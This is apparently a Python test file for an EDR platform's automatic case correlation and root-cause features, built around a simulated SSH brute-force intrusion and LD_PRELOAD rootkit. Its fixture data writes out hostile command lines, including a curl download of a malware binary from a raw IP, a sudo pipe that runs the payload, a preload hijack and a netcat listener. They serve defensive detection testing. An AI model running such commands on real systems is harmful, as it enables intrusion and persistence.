"""Casos automáticos (openedr/auto_cases.py) e causa raiz (openedr/root_cause.py) contra os stores reais.

O cenário é o da invasão do ``ubuntu24`` no lab (2026-12-04): força bruta SSH, login por senha como root (sessão 9),
``sftp-server`` gravando ``/root/.16`` e o ``.16`` instalando um rootkit em ``/etc/ld.so.preload``.
"""

import json
import time
import uuid
from typing import Any

import pytest

from openedr import auto_cases
from openedr.models import Alert
from openedr.settings import get_settings
from tests import agent_rows
from tests.conftest import auth, enroll, feed_request, login, make_enrollment_token, make_tenant, make_user

BOOT = "ca983a9b"


@pytest.fixture
def auto_on(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(get_settings(), "auto_cases_enabled", True)


def _node(pid: int, ppid: int, exe: str, cmdline: str, start: int, tick: int = 302234) -> dict[str, Any]:
    return {
        "exe": exe,
        "pid": pid,
        "ppid": ppid,
        "uid": 0,
        "euid": 0,
        "user": "root",
        "guid": f"{BOOT}:{pid}:{tick}",
        "start": start,
        "cmdline": cmdline,
    }


def _session_lineage(t: int, *top: dict[str, Any]) -> list[dict[str, Any]]:
    """``top`` (the process first) under ``sudo sh -c /root/.16`` of SSH session 9, then the listener and init."""
    return [
        *top,
        _node(4227, 4226, "/usr/bin/sh", "sh -c '/root/.16'", t - 5),
        _node(4226, 4224, "/usr/bin/sudo", "sudo -S sh -c '/root/.16'", t - 5),
        _node(4224, 3981, "/bin/bash", "bash -c echo '123456' | sudo -S sh -c '/root/.16'", t - 6),
        _node(3981, 1736, "/usr/sbin/sshd", "/usr/sbin/sshd -D -R", t - 90, 293819),
        {
            "pid": 1736,
            "ppid": 1,
            "guid": f"{BOOT}:1736:1921",
            "cmdline": "sshd: /usr/sbin/sshd -D [listener] 1 of 10-100 startups",
        },
        {"pid": 1, "ppid": 0, "guid": f"{BOOT}:1:11", "cmdline": "/sbin/init"},
    ]


def _detection(
    alert_id: str,
    pid: int,
    severity: str,
    name: str,
    exe: str,
    lineage: list[dict[str, Any]],
    ts: int,
    session: str = "9",
) -> dict[str, Any]:
    row = agent_rows.detection(alert_id, pid, severity, name=name, exe=exe, ts=ts)
    me = lineage[0]
    row["columns"].update(
        process_guid=me["guid"],
        parent_guid=lineage[1]["guid"] if len(lineage) > 1 else "",
        lineage=json.dumps(lineage),
        session_id=session,
        loginuid="0",
        login_user="root",
        cmdline=me.get("cmdline", ""),
        ppid=str(me.get("ppid", 1)),
        context_source="engine",
    )
    return row


def _send(gw, device: dict[str, Any], rows: list[dict[str, Any]], batch: int) -> None:
    body, headers = feed_request(device, rows, batch_id=batch)
    r = gw.post(f"/devices/{device['device_id']}/feeds/scheduled_query", content=body, headers=headers)
    assert r.status_code == 202, r.text


def _alerts(api, headers: dict[str, str], device_id: str) -> dict[str, dict[str, Any]]:
    items = api.get("/api/alerts", params={"device_id": device_id, "status": ""}, headers=headers).json()["items"]
    return {a["title"]: a for a in items}


def _setup(api, gw, hostname: str = "ubuntu24") -> tuple[dict[str, str], dict[str, Any]]:
    tenant = make_tenant()
    _, analyst = make_user(tenant, "analyst")
    headers = auth(login(api, analyst))
    device = enroll(gw, make_enrollment_token(tenant), hostname=hostname)
    return headers, device


def test_one_intrusion_becomes_one_automatic_case_with_the_reason_of_each_link(api, gw, auto_on):
    headers, device = _setup(api, gw)
    t = int(time.time()) - 5 * 3600
    dot16 = _node(4230, 4229, "/root/.16", "/root/.16", t)
    child = _node(4231, 4230, "/bin/sh", "sh -c LD_PRELOAD=/usr/local/lib/libcommon.so.bak timeout 20 top", t)
    _send(
        gw,
        device,
        [
            _detection("ac18ee-1", 4231, "critical", "Preload hijack", "/bin/sh", _session_lineage(t, child, dot16), t),
            # The same malware, another alert: shares the process (.16), the session and the image.
            _detection(
                "ac18ee-2", 4230, "high", "Agent preload tamper", "/root/.16", _session_lineage(t, dot16), t + 20
            ),
        ],
        1,
    )
    # Ten minutes later the sensor goes quiet: no shared key, but the same device while the attack goes on.
    silenced = agent_rows.detection(
        "ac18ee-3", 888, "high", name="Sensor silenced", exe="/opt/sensor-spl/bin/x", ts=t + 600
    )
    silenced["columns"]["policy_id"] = "SENSOR-SILENCED"
    # Hours later, an unrelated high alert under init: never the same case.
    other = _detection(
        "ac18ee-4",
        9001,
        "high",
        "Unrelated",
        "/usr/bin/nc",
        [_node(9001, 1, "/usr/bin/nc", "nc -l 4444", t + 4 * 3600), {"pid": 1, "ppid": 0, "guid": f"{BOOT}:1:11"}],
        t + 4 * 3600,
        session="",
    )
    _send(gw, device, [silenced, other], 2)

    alerts = _alerts(api, headers, device["device_id"])
    case_id = alerts["Preload hijack"]["case_id"]
    assert case_id
    assert alerts["Agent preload tamper"]["case_id"] == case_id
    assert alerts["Sensor silenced"]["case_id"] == case_id
    assert alerts["Unrelated"]["case_id"] not in (None, case_id)

    case = api.get(f"/api/cases/{case_id}", headers=headers).json()
    assert case["auto"] is True
    assert case["priority"] == "critical"
    assert case["assignee_id"] is None
    assert case["title"].endswith(" em ubuntu24")
    assert case["alert_total"] == 3
    created = [e for e in case["events"] if e["kind"] == "created"]
    assert created and created[0]["detail"]["auto"] is True
    reasons = {
        a["title"]: a["reasons"] for e in case["events"] if e["kind"] == "auto_linked" for a in e["detail"]["alerts"]
    }
    assert reasons["Preload hijack"] == [auto_cases.OPENED_REASON]
    assert "mesmo processo ou linhagem" in reasons["Agent preload tamper"]
    assert "mesma sessão de login" in reasons["Agent preload tamper"]
    assert reasons["Sensor silenced"] == [auto_cases.PROXIMITY_REASON]
    listed = api.get("/api/cases", headers=headers).json()["items"]
    assert {c["id"]: c["auto"] for c in listed}[case_id] is True


def test_a_medium_alert_waits_for_the_high_one_and_an_operational_signal_never_opens(api, gw, auto_on):
    headers, device = _setup(api, gw)
    t = int(time.time()) - 300
    shell = _node(5001, 4224, "/tmp/x", "/tmp/x", t)
    _send(gw, device, [_detection("acm-1", 5001, "medium", "Recon", "/tmp/x", _session_lineage(t, shell), t)], 1)
    window = agent_rows.detection("acm-2", 1, "high", name="Install window", exe="/opt/sensor-spl/bin/a", ts=t)
    window["columns"]["policy_id"] = "SENSOR-INSTALL-WINDOW"
    _send(gw, device, [window], 2)
    alerts = _alerts(api, headers, device["device_id"])
    assert alerts["Recon"]["case_id"] is None
    assert alerts["Install window"]["case_id"] is None
    _send(
        gw, device, [_detection("acm-3", 5001, "high", "Persistence", "/tmp/x", _session_lineage(t, shell), t + 30)], 3
    )
    alerts = _alerts(api, headers, device["device_id"])
    assert alerts["Persistence"]["case_id"]
    assert alerts["Recon"]["case_id"] == alerts["Persistence"]["case_id"]


def test_an_alert_the_analyst_removed_never_comes_back_and_the_case_forgets_its_keys(api, gw, auto_on):
    headers, device = _setup(api, gw)
    t = int(time.time()) - 300
    a = _node(6001, 4224, "/tmp/a", "/tmp/a", t)
    b = _node(6002, 1, "/tmp/b", "/tmp/b", t)
    _send(
        gw,
        device,
        [
            _detection("acr-1", 6001, "high", "First", "/tmp/a", _session_lineage(t, a), t),
            _detection(
                "acr-2",
                6002,
                "high",
                "Second",
                "/tmp/b",
                [b, {"pid": 1, "ppid": 0, "guid": f"{BOOT}:1:11"}],
                t + 60,
                "",
            ),
        ],
        1,
    )
    alerts = _alerts(api, headers, device["device_id"])
    case_id = alerts["First"]["case_id"]
    assert alerts["Second"]["case_id"] == case_id  # same device, one minute apart
    removed = api.delete(f"/api/cases/{case_id}/alerts/{alerts['Second']['id']}", headers=headers)
    assert removed.status_code == 200, removed.text
    # Another alert of the removed one's process: it joins by time (an automatic case), never by the removed keys…
    _send(gw, device, [_detection("acr-3", 6002, "high", "Third", "/tmp/b", [b], t + 120, "")], 2)
    alerts = _alerts(api, headers, device["device_id"])
    assert alerts["Second"]["case_id"] is None
    third = api.get(f"/api/cases/{case_id}", headers=headers).json()["events"]
    linked = [a for e in third if e["kind"] == "auto_linked" for a in e["detail"]["alerts"] if a["title"] == "Third"]
    assert linked and linked[0]["reasons"] == [auto_cases.PROXIMITY_REASON]


def test_an_analysts_case_learns_the_keys_of_what_it_links_and_takes_no_alert_by_time(api, gw, auto_on):
    headers, device = _setup(api, gw)
    t = int(time.time()) - 300
    shell = _node(7001, 4224, "/dev/shm/k", "/dev/shm/k", t)
    _send(gw, device, [_detection("aca-1", 7001, "medium", "Odd", "/dev/shm/k", _session_lineage(t, shell), t)], 1)
    odd = _alerts(api, headers, device["device_id"])["Odd"]
    created = api.post("/api/cases", headers=headers, json={"title": "Investigação manual", "alert_id": odd["id"]})
    assert created.status_code == 201, created.text
    assert created.json()["auto"] is False
    _send(
        gw,
        device,
        [_detection("aca-2", 7001, "high", "Odd again", "/dev/shm/k", _session_lineage(t, shell), t + 10)],
        2,
    )
    alerts = _alerts(api, headers, device["device_id"])
    assert alerts["Odd again"]["case_id"] == created.json()["id"]


def test_the_root_cause_names_the_login_the_brute_force_and_who_wrote_the_binary(api, gw, auto_on):
    headers, device = _setup(api, gw)
    t = int(time.time()) - 900
    failures = [
        agent_rows.item(
            "user_events",
            {
                "message": "login_failed",
                "address": "195.178.110.228",
                "pid": str(3800 + i),
                "type": "1112",
                "time": str(t - 500 + i * 60),
            },
            t - 500 + i * 60,
        )
        for i in range(7)
    ]
    login_ok = agent_rows.item(
        "user_events",
        {"message": "login_ok", "address": "195.178.110.228", "pid": "3981", "type": "1112", "time": str(t - 88)},
        t - 88,
    )
    upload = agent_rows.file(4186, "/usr/lib/openssh/sftp-server", "create", "/root/.16", ts=t - 60)
    download = agent_rows.process(
        4250, 4249, "/usr/bin/curl", "curl -Lko .16 http://5.189.149.171/f/brute/m/.16_x86_64", ts=t - 40
    )
    dot16 = _node(4230, 4229, "/root/.16", "/root/.16", t)
    alert = _detection("aco-1", 4230, "critical", "Preload hijack", "/root/.16", _session_lineage(t, dot16), t)
    _send(gw, device, [*failures, login_ok, upload, download, alert], 1)
    found = _alerts(api, headers, device["device_id"])["Preload hijack"]

    origin = api.get(f"/api/alerts/{found['id']}/origin", headers=headers)
    assert origin.status_code == 200, origin.text
    o = origin.json()
    assert o["entry"]["kind"] == "remote_login"
    assert o["entry"]["address"] == "195.178.110.228"
    assert o["entry"]["user"] == "root"
    assert o["entry"]["failures"]["count"] == 7
    assert [f["via"] for f in o["files"]] == ["ssh_upload"]
    assert o["files"][0]["by"]["exe"] == "/usr/lib/openssh/sftp-server"
    assert o["downloads"][0]["urls"] == ["http://5.189.149.171/f/brute/m/.16_x86_64"]
    assert "195.178.110.228" in o["summary"] and "força bruta" in o["summary"]
    kinds = [s["kind"] for s in o["chain"]]
    assert kinds[:3] == ["auth_failures", "login", "file"]
    assert kinds[-1] == "alert"
    assert not any("sshd" in s["text"] for s in o["chain"] if s["kind"] == "exec")  # the entry is the login, not sshd
    assert o["gaps"] == []
    by_case = api.get(f"/api/cases/{found['case_id']}/origin", headers=headers).json()
    assert by_case["alert_id"] == found["id"]


def test_the_root_cause_says_what_it_does_not_know(api, gw, auto_on):
    headers, device = _setup(api, gw)
    t = int(time.time()) - 60
    row = agent_rows.detection("acg-1", 4321, "high", name="Old agent", exe="/tmp/y", ts=t)
    _send(gw, device, [row], 1)
    found = _alerts(api, headers, device["device_id"])["Old agent"]
    o = api.get(f"/api/alerts/{found['id']}/origin", headers=headers).json()
    assert o["entry"] is None
    assert any("linhagem" in g for g in o["gaps"])


def test_correlation_keys_skip_the_hosts_roots_and_system_images():
    t = 1_796_419_600
    alert = Alert(
        device_id=uuid.UUID(int=1),
        summary={
            "process_guid": f"{BOOT}:4231:302234",
            "exe": "/bin/sh",
            "sha256": "86" * 32,
            "session_id": "9",
            "context": {"lineage": _session_lineage(t, _node(4231, 4230, "/bin/sh", "sh -c x", t))},
        },
    )
    keys = auto_cases.correlation_keys(alert)
    dev = str(uuid.UUID(int=1))
    assert f"p:{dev}:{BOOT}:3981:293819" in keys  # the session's sshd
    assert f"p:{dev}:{BOOT}:1736:1921" not in keys  # the listener
    assert f"p:{dev}:{BOOT}:1:11" not in keys  # init
    assert f"s:{dev}:{BOOT}:9" in keys
    assert not any(k.startswith(("x:", "h:")) for k in keys)  # /bin/sh is a system image
    tamper = Alert(
        device_id=uuid.UUID(int=1),
        summary={"details": "acao=negada guid=0b61f4dd:7470:311070 exe=-", "source_ip": "10.0.0.5"},
    )
    assert auto_cases.correlation_keys(tamper) == {f"p:{dev}:0b61f4dd:7470:311070": "p"}  # private IP: no key
    assert auto_cases.foreign_image("/root/.16") and not auto_cases.foreign_image("/usr/bin/curl")
    assert auto_cases.foreign_image("C:\\Users\\a\\x.exe") and not auto_cases.foreign_image("C:\\Windows\\x.exe")


def test_the_agents_alert_group_is_a_correlation_key_on_its_device_only():
    """The agent's alert group (groupingScope / propagatingAlertGroup / associateWithIncident) joins alerts the
    process lineage misses (a detached child, a container scope); a rule id or ``policy:`` group key never does."""
    group = "9f2c4be1a07d55c3e18b2a6d4f0c7e91"
    dev = str(uuid.UUID(int=2))
    grouped = Alert(device_id=uuid.UUID(int=2), group_key=group, summary={})
    assert auto_cases.correlation_keys(grouped) == {f"g:{dev}:{group}": "g"}
    for other in ("policy:RULE-X", "SENSOR-TAMPER-BLOCKED", "9F2C", ""):
        assert auto_cases.correlation_keys(Alert(device_id=uuid.UUID(int=2), group_key=other, summary={})) == {}
    assert auto_cases.REASONS["g"] == "mesmo grupo de alertas do agente"
